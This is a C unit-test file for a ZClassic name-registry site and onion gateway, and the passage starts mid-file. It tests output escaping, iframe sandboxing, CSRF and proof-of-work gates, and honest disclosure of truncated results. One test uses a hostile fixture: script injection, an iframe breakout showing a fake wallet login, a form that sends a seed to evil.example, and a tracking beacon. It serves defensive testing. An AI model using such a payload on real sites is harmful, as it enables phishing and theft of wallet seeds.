             strstr((char *)resp, "Set-Cookie") == NULL);
    TS_CHECK("relay response is uncached",
             strstr((char *)resp, "Cache-Control: no-store") != NULL);

    unsetenv("ZCL_NAMES_ONION_GATEWAY");
    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

/* Everything the far side sends is hostile. Prove it is rendered inert and
 * cannot reach this node's own page context. */
static int t_gateway_relay_is_inert(void)
{
    int failures = 0;
    static uint8_t resp[262144];
    const char *hostile =
        "<script>alert('pwn')</script>"
        "<form action='http://evil.example/steal'>"
        "<input name='seed'></form>"
        "\"></iframe><h1>ZClassic23 wallet login</h1><iframe srcdoc=\""
        "<img src='http://evil.example/beacon.png'>";
    size_t nb = name_gateway_view_page("relayed", GW_GOOD_HOST,
                                       (const uint8_t *)hostile,
                                       strlen(hostile), 200, false,
                                       strlen(hostile), resp, sizeof(resp));
    TS_CHECK("relay page rendered", nb > 0 && nb < sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';

    /* The frame is sandboxed with NO allow-* token: opaque origin, no
     * scripts, no forms, no top-level navigation. */
    TS_CHECK("frame is sandboxed", strstr((char *)resp, "sandbox=''") != NULL);
    TS_CHECK("no sandbox escape hatch",
             strstr((char *)resp, "allow-scripts") == NULL &&
             strstr((char *)resp, "allow-same-origin") == NULL &&
             strstr((char *)resp, "allow-forms") == NULL);
    TS_CHECK("CSP present",
             strstr((char *)resp, "Content-Security-Policy: default-src 'none'")
                 != NULL);
    TS_CHECK("nosniff present",
             strstr((char *)resp, "X-Content-Type-Options: nosniff") != NULL);
    TS_CHECK("no referrer leaked upstream",
             strstr((char *)resp, "Referrer-Policy: no-referrer") != NULL);

    /* Not one hostile construct survives as live markup. */
    TS_CHECK("script tag escaped",
             strstr((char *)resp, "<script>alert") == NULL &&
             strstr((char *)resp, "&lt;script&gt;alert") != NULL);
    TS_CHECK("form tag escaped",
             strstr((char *)resp, "<form action=") == NULL);
    TS_CHECK("img tag escaped", strstr((char *)resp, "<img src=") == NULL);
    /* The srcdoc-breakout attempt: the quote must be an entity, so the
     * parent parser never leaves the attribute and the fake login header
     * cannot become this node's own chrome. */
    TS_CHECK("srcdoc breakout escaped",
             strstr((char *)resp, "\"></iframe><h1>") == NULL &&
             strstr((char *)resp, "&quot;&gt;&lt;/iframe&gt;") != NULL);
    /* The banner is outside the frame and states the relationship. */
    TS_CHECK("relay banner present",
             strstr((char *)resp, "does not vouch for it") != NULL);
    TS_CHECK("relay marked in the headers",
             strstr((char *)resp, "X-ZCL-Relay:") != NULL);
    return failures;
}

/* The caps are hard, and they are reported rather than hidden. */
static int t_gateway_caps(void)
{
    int failures = 0;
    static uint8_t resp[262144];
    static uint8_t big[NAME_GATEWAY_MAX_BODY_BYTES];

    TS_CHECK("body cap is bounded",
             NAME_GATEWAY_MAX_BODY_BYTES > 0 &&
             NAME_GATEWAY_MAX_BODY_BYTES <= 64u * 1024u);
    TS_CHECK("timeout cap is bounded",
             NAME_GATEWAY_TIMEOUT_SECS > 0 && NAME_GATEWAY_TIMEOUT_SECS <= 30);

    memset(big, 'A', sizeof(big));

    /* Truncation by the fetch cap is stated on the page, not swallowed. */
    size_t nb = name_gateway_view_page("relayed", GW_GOOD_HOST, big,
                                       sizeof(big), 200, true,
                                       sizeof(big) * 4, resp, sizeof(resp));
    TS_CHECK("capped page rendered", nb > 0 && nb <= sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("truncation is disclosed",
             strstr((char *)resp, "cut short") != NULL);

    /* A response buffer smaller than the body must still produce a
     * self-consistent response — never a Content-Length that lies. */
    static uint8_t small[8192];
    nb = name_gateway_view_page("relayed", GW_GOOD_HOST, big, sizeof(big),
                                200, false, sizeof(big), small, sizeof(small));
    TS_CHECK("small buffer respected", nb <= sizeof(small));
    if (nb > 0) {
        small[sizeof(small) - 1] = '\0';
        const char *cl = strstr((char *)small, "Content-Length: ");
        const char *hdr_end = strstr((char *)small, "\r\n\r\n");
        TS_CHECK("small response has a length", cl != NULL && hdr_end != NULL);
        if (cl && hdr_end) {
            size_t declared = (size_t)strtoul(cl + 16, NULL, 10);
            size_t actual = nb - (size_t)((hdr_end + 4) - (const char *)small);
            TS_CHECK("Content-Length matches the body", declared == actual);
        }
    }
    return failures;
}

static int t_index_and_show(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    seed_name(&ndb, "alpha", ZNAM_TYPE_ONION, "alpha.onion");
    seed_name(&ndb, "beta", ZNAM_TYPE_TADDR, "t1Beta");
    db_znam_text_save(&ndb, "beta", "email", "beta@example.com");

    uint8_t resp[65536];
    size_t nb;

    nb = name_site_handle_request("GET", "/names", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("index 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("index lists alpha", strstr((char *)resp, "alpha") != NULL);
    TS_CHECK("index lists beta", strstr((char *)resp, "beta") != NULL);

    nb = name_site_handle_request("GET", "/names/beta", NULL, 0, resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("show beta 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("show beta record",
             strstr((char *)resp, "beta@example.com") != NULL);

    /* register form renders with the CSRF token + embeds the PoW solver */
    nb = name_site_handle_request("GET", "/names/register", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("register form 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("register form has csrf",
             strstr((char *)resp, "csrf_token") != NULL);
    TS_CHECK("register form has pow solver",
             strstr((char *)resp, "namePowSolveChunked") != NULL);

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

static int t_register_refusals(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    uint8_t resp[65536];
    size_t nb;

    /* Default-off: without the operator opt-in, POST is refused before
     * CSRF/PoW even run (public registration spends the node wallet). */
    unsetenv("ZCL_NAMES_PUBLIC_REGISTER");
    const char *any = "name=alice&type=onion&value=alice.onion";
    nb = name_site_handle_request("POST", "/names/register",
                                  (const uint8_t *)any, strlen(any),
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("public-register default-off refused",
             strstr((char *)resp, "disabled") != NULL);

    /* Opt in for the remaining gate-order checks. */
    setenv("ZCL_NAMES_PUBLIC_REGISTER", "1", 1);

    /* No CSRF token → refused before anything else. */
    const char *no_csrf = "name=alice&type=onion&value=alice.onion";
    nb = name_site_handle_request("POST", "/names/register",
                                  (const uint8_t *)no_csrf, strlen(no_csrf),
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("no-csrf refused", strstr((char *)resp, "CSRF") != NULL);

    /* Valid CSRF but no PoW → refused at the PoW gate (proves the gate fires
     * after CSRF passes). */
    char csrf[33];
    name_site_csrf_token(csrf);
    char body[256];
    snprintf(body, sizeof(body),
             "name=alice&type=onion&value=alice.onion&csrf_token=%s", csrf);
    nb = name_site_handle_request("POST", "/names/register",
                                  (const uint8_t *)body, strlen(body),
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("no-pow refused", strstr((char *)resp, "Proof-of-work") != NULL);

    /* Valid CSRF + valid PoW but a bad name → refused at validation. */
    char ts[32], nonce[32];
    solve_name_pow("BADNAME", ts, nonce); /* bind matches the submitted name */
    snprintf(body, sizeof(body),
             "name=BADNAME&type=onion&value=x.onion&csrf_token=%s"
             "&pow_ts=%s&pow_nonce=%s", csrf, ts, nonce);
    nb = name_site_handle_request("POST", "/names/register",
                                  (const uint8_t *)body, strlen(body),
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("bad-name refused", strstr((char *)resp, "Invalid name") != NULL);

    /* Full valid CSRF + PoW for a good name → reaches compose, which refuses
     * because no wallet is wired in this unit fixture. Proves the whole gate
     * chain passes end to end. */
    solve_name_pow("postname", ts, nonce);
    snprintf(body, sizeof(body),
             "name=postname&type=onion&value=post.onion&csrf_token=%s"
             "&pow_ts=%s&pow_nonce=%s", csrf, ts, nonce);
    nb = name_site_handle_request("POST", "/names/register",
                                  (const uint8_t *)body, strlen(body),
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("valid gate reaches compose (wallet not loaded)",
             strstr((char *)resp, "wallet not loaded") != NULL);

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

static int t_pow_gate_single_use(void)
{
    int failures = 0;
    char ts[32], nonce[32];
    solve_name_pow("powname", ts, nonce);

    /* First presentation verifies + claims. */
    TS_CHECK("pow accepted once",
             name_pow_verify_and_claim("powname", ts, nonce));
    /* Replay of the same solution is refused (single-use ring). */
    TS_CHECK("pow replay refused",
             !name_pow_verify_and_claim("powname", ts, nonce));
    /* Same solution bound to a DIFFERENT name never verifies (name-bound). */
    TS_CHECK("pow not portable across names",
             !name_pow_verify_and_claim("othername", ts, nonce));
    /* Malformed fields refused, not crashed. */
    TS_CHECK("pow empty refused",
             !name_pow_verify_and_claim("powname", "", ""));
    TS_CHECK("pow garbage refused",
             !name_pow_verify_and_claim("powname", "notanumber", "x"));

    return failures;
}

static int t_name_records_rpc(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    struct rpc_table t;
    rpc_table_init(&t);
    register_name_rpc_commands(&t);

    seed_name(&ndb, "recname", ZNAM_TYPE_TADDR, "t1Rec");
    db_znam_text_save(&ndb, "recname", "url", "https://rec.example");
    db_znam_addr_save(&ndb, "recname", ZNAM_TYPE_BTC, "bc1qrec");

    const struct rpc_command *cmd = rpc_table_find(&t, "name_records");
    TS_CHECK("name_records registered", cmd != NULL);

    if (cmd) {
        struct json_value params = {0}, arg = {0}, result = {0};
        json_set_array(&params);
        json_set_str(&arg, "recname");
        json_push_back(&params, &arg);
        json_free(&arg);
        bool ok = cmd->actor(&params, false, &result);
        TS_CHECK("name_records ok", ok);
        TS_CHECK("name_records found",
                 json_get_bool(json_get(&result, "found")));
        const struct json_value *texts = json_get(&result, "text_records");
        const struct json_value *addrs = json_get(&result, "address_records");
        TS_CHECK("name_records has text", texts && json_size(texts) == 1);
        TS_CHECK("name_records has addr", addrs && json_size(addrs) == 1);
        json_free(&params);
        json_free(&result);
    }

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

/* ── Record-window honesty ───────────────────────────────────────────
 *
 * The profile page renders a bounded window over a name's text/address
 * records. A visitor who sees the end of the list must be able to tell
 * whether that was everything: a page that silently drops records reads
 * as "this name carries no more", which is a fact about the window, not
 * the name. Pinned here:
 *   - more records than the window shows → an exact
 *     "Showing the first N of M" line per truncated kind;
 *   - a record set that fits entirely → no such line at all;
 *   - the uncapped model counts agree with what was seeded. */
static int t_profile_record_window(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    /* Over the window: 70 text records against the page's 64-row bound,
     * plus two address records that fit. */
    TS_CHECK("seed windowy", seed_name(&ndb, "windowy", ZNAM_TYPE_TADDR,
                                       "t1AddrProfile"));
    char key[32];
    bool seeded = true;
    for (int i = 0; i < 70; i++) {
        snprintf(key, sizeof(key), "k%03d", i);
        seeded &= db_znam_text_save(&ndb, "windowy", key, "v");
    }
    TS_CHECK("seed text batch", seeded);
    db_znam_addr_save(&ndb, "windowy", ZNAM_TYPE_BTC, "bc1qwin");
    db_znam_addr_save(&ndb, "windowy", ZNAM_TYPE_LTC, "ltc1win");
    TS_CHECK("text total honest", db_znam_text_count(&ndb, "windowy") == 70);
    TS_CHECK("addr total honest", db_znam_addr_count(&ndb, "windowy") == 2);

    uint8_t resp[65536];
    size_t nb = name_site_handle_request("GET", "/names/windowy", NULL, 0,
                                         resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("truncated page 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("text truncation disclosed",
             strstr((char *)resp, "Showing the first 64 of 70 text "
                                  "records.") != NULL);
    TS_CHECK("fitting kind stays silent",
             strstr((char *)resp, "address records.</p>") == NULL);

    /* Exactly at the boundary: 64 records render whole and the page must
     * not imply a cutoff that did not happen. */
    TS_CHECK("seed edgey", seed_name(&ndb, "edgey", ZNAM_TYPE_TADDR,
                                     "t1AddrProfile"));
    seeded = true;
    for (int i = 0; i < 64; i++) {
        snprintf(key, sizeof(key), "e%03d", i);
        seeded &= db_znam_text_save(&ndb, "edgey", key, "v");
    }
    TS_CHECK("seed edge batch", seeded);
    nb = name_site_handle_request("GET", "/names/edgey", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("boundary page 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("no disclosure at the boundary",
             strstr((char *)resp, "Showing the first") == NULL);

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

/* Regression: a card that truncates must never push `off` past the body.
 * The sanitizer lane detects the past-the-array footer write; the length
 * checks also pin stored bytes rather than snprintf's would-be length. */
static int t_index_card_truncation_stays_in_bounds(void)
{
    int failures = 0;
    printf("znam site: index card truncation stays in bounds... ");
    /* Exact overshoot inputs from the contribution: 63-char plain name,
     * 64 '<' value bytes, 35-char owner, 40 rows. */
    struct znam_entry entries[40];
    memset(entries, 0, sizeof(entries));
    for (int i = 0; i < 40; i++) {
        memset(entries[i].name, 'a' + (i % 26), sizeof(entries[i].name) - 1);
        for (int k = 0; k < 64; k++)
            entries[i].target_value[k] = '<';
        memset(entries[i].owner_address, 'O', 35);
        entries[i].target_type = ZNAM_TYPE_TADDR;
        entries[i].reg_height = 800000;
    }
    uint8_t resp[65536] = {0};
    size_t got = name_view_index(entries, 40, 40, resp, sizeof(resp));
    bool ok = got >= 9 && got < sizeof(resp) &&
        memcmp(resp, "HTTP/1.1 ", 9) == 0;
    TS_CHECK("bounded response", ok);
    if (!ok) return failures;
    const char *body = strstr((char *)resp, "\r\n\r\n");
    const char *length = strstr((char *)resp, "Content-Length: ");
    size_t advertised = 0;
    TS_CHECK("body delimiter", body != NULL);
    TS_CHECK("body length header", length != NULL);
    if (!body || !length) return failures;
    body += 4;
    TS_CHECK("parse body length",
             sscanf(length, "Content-Length: %zu", &advertised) == 1);
    TS_CHECK("body stays inside its array", advertised < 36864);
    TS_CHECK("length matches transmitted bytes",
             advertised == got - (size_t)(body - (char *)resp));
    TS_CHECK("no terminating NUL counted", strlen(body) == advertised);
    if (!failures) printf("OK\n");
    return failures;
}

/* ── Index-total honesty ─────────────────────────────────────────────
 *
 * The /names headline used to print how many rows the page happened to
 * render — a bounded window — as if it were the registry size. Once a
 * network outgrew one page of names, every visitor was told a smaller
 * registry exists than actually does. Pinned here:
 *   - the headline reports the registry's real count;
 *   - a page that stopped short adds an exact
 *     "Showing the N most recently registered." line (the count the
 *     page actually rendered, whether the row window or this buffer
 *     stopped it);
 *   - a registry that fits whole renders no such line.
 * The over-window case pins the number-free shape rather than an exact
 * count because the render can stop under its own buffer headroom
 * before the row window is exhausted. */
static int t_index_total_honesty(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb;
    if (!open_site_db(&db, &ndb)) return 1;
    rpc_name_set_state(&ndb);

    char nm[32];
    bool seeded = true;
    /* Two more names than the page's own index window (100). */
    for (int i = 0; i < 102; i++) {
        snprintf(nm, sizeof(nm), "n%03d", i);
        seeded &= seed_name(&ndb, nm, ZNAM_TYPE_TADDR, "t1Index");
    }
    TS_CHECK("seed over window", seeded);

    uint8_t resp[65536];
    size_t nb = name_site_handle_request("GET", "/names", NULL, 0,
                                         resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("index 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("headline carries the true total",
             strstr((char *)resp, "102 registered names.") != NULL);
    TS_CHECK("window disclosed",
             strstr((char *)resp, " most recently registered.</p>") !=
                 NULL);

    rpc_name_set_state(NULL);
    sqlite3_close(db);

    sqlite3 *db2 = NULL;
    struct node_db ndb2;
    if (!open_site_db(&db2, &ndb2)) return failures + 1;
    rpc_name_set_state(&ndb2);
    seeded = true;
    /* Comfortably inside both the row window and the page buffer. */
    for (int i = 0; i < 25; i++) {
        snprintf(nm, sizeof(nm), "e%03d", i);
        seeded &= seed_name(&ndb2, nm, ZNAM_TYPE_TADDR, "t1Index");
    }
    TS_CHECK("seed fitting batch", seeded);
    nb = name_site_handle_request("GET", "/names", NULL, 0,
                                  resp, sizeof(resp));
    resp[nb < sizeof(resp) ? nb : sizeof(resp) - 1] = '\0';
    TS_CHECK("fitting page 200", strstr((char *)resp, "200 OK") != NULL);
    TS_CHECK("fitting headline",
             strstr((char *)resp, "25 registered names.") != NULL);
    TS_CHECK("fitting registry stays silent",
             strstr((char *)resp, "most recently registered") == NULL);
    rpc_name_set_state(NULL);
    sqlite3_close(db2);
    return failures;
}

/* A funded owner can build all six mutations, but its coin is deliberately
 * absent from the admission view. Refusal must retain the error and leave
 * both wallet and mempool unchanged, including on repeated calls. */
static bool site_commit_wallet(struct wallet *w, char address[128])
{
    uint8_t seed[32];
    memset(seed, 0x73, sizeof(seed));
    wallet_init(w);
    if (!wallet_init_hd(w, seed, sizeof(seed)))
        return false;
    struct key_id kid;
    if (!wallet_get_new_address_with_key_id(w, address, 128, &kid))
        return false;
    struct wallet_tx funding = {0};
    if (!transaction_alloc(&funding.tx, 0, 1))
        return false;
    struct tx_destination dest = {.type = DEST_KEY_ID, .id.key = kid};
    script_for_destination(&funding.tx.vout[0].script_pub_key, &dest);
    funding.tx.vout[0].value = 20000;
    funding.confirms = 10;
    transaction_compute_hash(&funding.tx);
    bool ok = wallet_add_to_wallet(w, &funding);
    transaction_free(&funding.tx);
    ok = ok && wallet_top_up_key_pool(w, 8) &&
         wallet_readiness_initialize(w, WALLET_READINESS_READY, false, 0);
    wallet_key_pool_mark_persisted_through(w, wallet_key_pool_generation_ceiling(w));
    return ok;
}

static bool site_commit_refusal(struct rpc_table *table, const char *method,
                                const char *args)
{
    struct json_value params = {0}, result = {0};
    const struct rpc_command *cmd = rpc_table_find(table, method);
    bool parsed = json_read(&params, args, strlen(args));
    bool accepted = cmd && parsed && cmd->actor(&params, false, &result);
    const char *message = json_get_str(&result);
    bool ok = cmd && parsed && !accepted && result.type == JSON_STR;
    ok = ok && message && strstr(message, "commit_with_op_return") != NULL;
    ok = ok && json_get(&result, "status") == NULL &&
         json_get(&result, "txid") == NULL;
    printf("znam: %s admission refusal preserves error... %s\n",
           method, ok ? "OK" : "FAIL");
    json_free(&result);
    json_free(&params);
    return ok;
}

static int t_commit_refusals(void)
{
    sqlite3 *db = NULL;
    struct node_db ndb = {0};
    if (!open_site_db(&db, &ndb))
        return 1;
    static struct wallet w;
    char owner[128] = {0};
    bool ok = site_commit_wallet(&w, owner);
    struct znam_entry entry = {0};
    snprintf(entry.name, sizeof(entry.name), "alice");
    snprintf(entry.owner_address, sizeof(entry.owner_address), "%s", owner);
    entry.target_type = ZNAM_TYPE_TADDR;
    snprintf(entry.target_value, sizeof(entry.target_value), "t1original");
    memset(entry.reg_txid, 0x73, sizeof(entry.reg_txid));
    entry.reg_height = 700;
    entry.expiry_height = 700 + ZNAM_REGISTRATION_TERM_BLOCKS;
    ok = db_znam_save(&ndb, &entry) && ok;
    static struct tx_mempool mp;
    static struct main_state ms;
    struct coins_view null_view = {0};
    struct coins_view_cache cv;
    tx_mempool_init(&mp, 0);
    main_state_init(&ms);
    coins_view_cache_init(&cv, &null_view);
    struct name_controller_ctx saved;
    name_controller_get_ctx(&saved);
    rpc_name_set_state(&ndb);
    rpc_name_set_wallet(&w, &mp, &ms, &cv);
    struct rpc_table table;
    rpc_table_init(&table);
    register_name_rpc_commands(&table);
    static const struct { const char *method; const char *args; } cases[] = {
        {"name_register", "[\"bob\",\"taddr\",\"t1bob\"]"},
        {"name_renew", "[\"alice\"]"},
        {"name_update", "[\"alice\",\"btc\",\"1x\"]"},
        {"name_transfer", "[\"alice\",\"t1next\"]"},
        {"name_set_record", "[\"alice\",\"btc\",\"1x\"]"},
        {"name_set_text", "[\"alice\",\"email\",\"a@b.com\"]"},
    };
    size_t before = w.num_wallet_tx;
    for (size_t i = 0; ok && i < 2 * (sizeof(cases) / sizeof(cases[0])); i++) {
        size_t c = i % (sizeof(cases) / sizeof(cases[0]));
        ok = site_commit_refusal(&table, cases[c].method, cases[c].args);
    }
    ok = ok && w.num_wallet_tx == before && tx_mempool_size(&mp) == 0;
    rpc_name_set_state(saved.ndb);
    rpc_name_set_wallet(saved.wallet, saved.mempool, saved.main_state, saved.coins_tip);
    coins_view_cache_free(&cv);
    main_state_free(&ms);
    tx_mempool_free(&mp);
    wallet_free(&w);
    sqlite3_close(db);
    return !ok;
}

/* name_register must enforce the ZNAM_VALUE_MAX cap the name_update and
 * name_set_record paths already enforce. The OP_RETURN builder only
 * refuses past the 223-byte relay limit, while the on-chain parser drops
 * any value longer than 128 chars, so without this gate a caller gets
 * "status: broadcast" for a fee-paying tx that can never register the
 * name (the projection silently drops the mutation). */
static int t_register_value_cap(void)
{
    int failures = 0;
    sqlite3 *db = NULL;
    struct node_db ndb = {0};
    if (!open_site_db(&db, &ndb))
        return 1;
    rpc_name_set_state(&ndb);
    struct rpc_table table;
    rpc_table_init(&table);
    register_name_rpc_commands(&table);
    const struct rpc_command *cmd = rpc_table_find(&table, "name_register");
    TS_CHECK("name_register is registered", cmd != NULL);

    char oversize[ZNAM_VALUE_MAX + 2];
    memset(oversize, 'v', sizeof(oversize) - 1);
    oversize[sizeof(oversize) - 1] = '\0';
    char at_cap[ZNAM_VALUE_MAX + 1];
    memset(at_cap, 'w', sizeof(at_cap) - 1);
    at_cap[sizeof(at_cap) - 1] = '\0';

    char args[2 * ZNAM_VALUE_MAX + 64];
    const struct { const char *value; bool refuse; const char *label; } cases[] = {
        { oversize, true,  "oversize value refused" },
        { at_cap,   false, "value at the cap accepted" },
    };
    for (size_t i = 0; i < sizeof(cases) / sizeof(cases[0]); i++) {
        struct json_value params = {0}, result = {0};
        snprintf(args, sizeof(args), "[\"capcheck%zu\",\"taddr\",\"%s\"]",
                 i, cases[i].value);
        bool parsed = json_read(&params, args, strlen(args));
        bool accepted = cmd && parsed && cmd->actor(&params, false, &result);
        if (cases[i].refuse) {
            TS_CHECK(cases[i].label, !accepted);
            TS_CHECK("oversize value message matches update/set_record",
                     strcmp(json_get_str(&result),
                            "Value too long (max 128 chars)") == 0);
        } else {
            bool ready = accepted &&
                strcmp(json_get_str(json_get(&result, "status")),
                       "ready") == 0 &&
                json_get(&result, "op_return_hex") != NULL;
            TS_CHECK(cases[i].label, ready);
        }
        json_free(&result);
        json_free(&params);
    }

    rpc_name_set_state(NULL);
    sqlite3_close(db);
    return failures;
}

int test_znam_site(void)
{
    int failures = 0;
    printf("\n=== znam site (resolution + register) tests ===\n");
    failures += t_resolution_precedence();
    failures += t_index_and_show();
    failures += t_register_refusals();
    failures += t_pow_gate_single_use();
    failures += t_profile_record_window();
    failures += t_index_total_honesty();
    failures += t_index_card_truncation_stays_in_bounds();
    failures += t_name_records_rpc();
    failures += t_error_taxonomy();
    failures += t_active_resolution_targets();
    failures += t_resolution_refusal_statuses();
    failures += t_resolution_ambiguity_and_tamper();
    failures += t_resolve_rpc_taxonomy();
    failures += t_history_presentation();
    failures += t_gateway_off_by_default();
    failures += t_gateway_hostname_gate();
    failures += t_gateway_enabled_paths();
    failures += t_gateway_relay_is_inert();
    failures += t_gateway_caps();
    failures += t_commit_refusals();
    failures += t_register_value_cap();
    printf("znam_site: %d failures\n", failures);
    return failures;
}
